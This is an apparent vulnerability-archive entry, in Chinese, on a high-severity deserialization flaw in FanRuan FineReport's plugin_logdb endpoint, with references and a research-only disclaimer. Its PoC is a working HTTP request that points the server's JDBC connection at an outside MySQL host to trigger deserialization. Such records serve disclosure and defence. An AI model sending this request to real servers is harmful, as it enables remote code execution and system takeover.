---
title: 帆软 WebReport plugin_logdb JDBC 漏洞
cve: ''
severity: 高危
type: 反序列化漏洞
vendor: 帆软
product: 帆软FineReport报表
published: '2024-12-10'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/2d00cf8c-b92f-4ed9-a08b-6fb006a04097
biupoc_url: https://poc.biu.life/ti/6A744MnoXj14g5PcUfiBR0kC61NZGWtj3hLEAf1kyZuzLTOv0QYHicjJ1ehjvqnAuYWfuxE4KUSzsoLWGBztgcZN
references:
- https://www.secevery.com/toBugInfo?id=1866428868099620866
- https://avd.aliyun.com/detail?id=AVD-2022-1418772
- https://zone.ci/aliyun/ali_highrisk/11444.html
- https://eddieivan01.github.io/fr-v9_0/
---

# 帆软 WebReport plugin_logdb JDBC 漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/6A744MnoXj14g5PcUfiBR0kC61NZGWtj3hLEAf1kyZuzLTOv0QYHicjJ1ehjvqnAuYWfuxE4KUSzsoLWGBztgcZN) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：反序列化漏洞
- **影响产品**：帆软FineReport报表
- **收录日期**：2024-12-10
- **PoC 状态**：Public

## 描述

反序列化漏洞主要发生在应用程序未对用户输入的序列化字符串进行充分检查的情况下，攻击者可以通过构造恶意的序列化数据来进行攻击，从而控制应用程序的行为，执行任意代码，访问或修改敏感数据，甚至可能导致整个系统的控制权被攻陷。

## PoC

```http
GET /WebReport/ReportServer?op=plugin_logdb&cmd=test&driver=com.mysql.jdbc.Driver&url=jdbc:mysql://114.114.114.114:9999/finelog_bbpt?useUnicode=true&characterEncoding=UTF-8&username=public&password=123 HTTP/1.1
```

独立文件：[`pocs/2024/2024_帆软-webreport-plugin-logdb-jdbc-漏洞.http`](../../pocs/2024/2024_帆软-webreport-plugin-logdb-jdbc-漏洞.http)


## 参考链接

- 来源：https://stack.chaitin.com/vuldb/detail/2d00cf8c-b92f-4ed9-a08b-6fb006a04097
- https://www.secevery.com/toBugInfo?id=1866428868099620866
- https://avd.aliyun.com/detail?id=AVD-2022-1418772
- https://zone.ci/aliyun/ali_highrisk/11444.html
- https://eddieivan01.github.io/fr-v9_0/
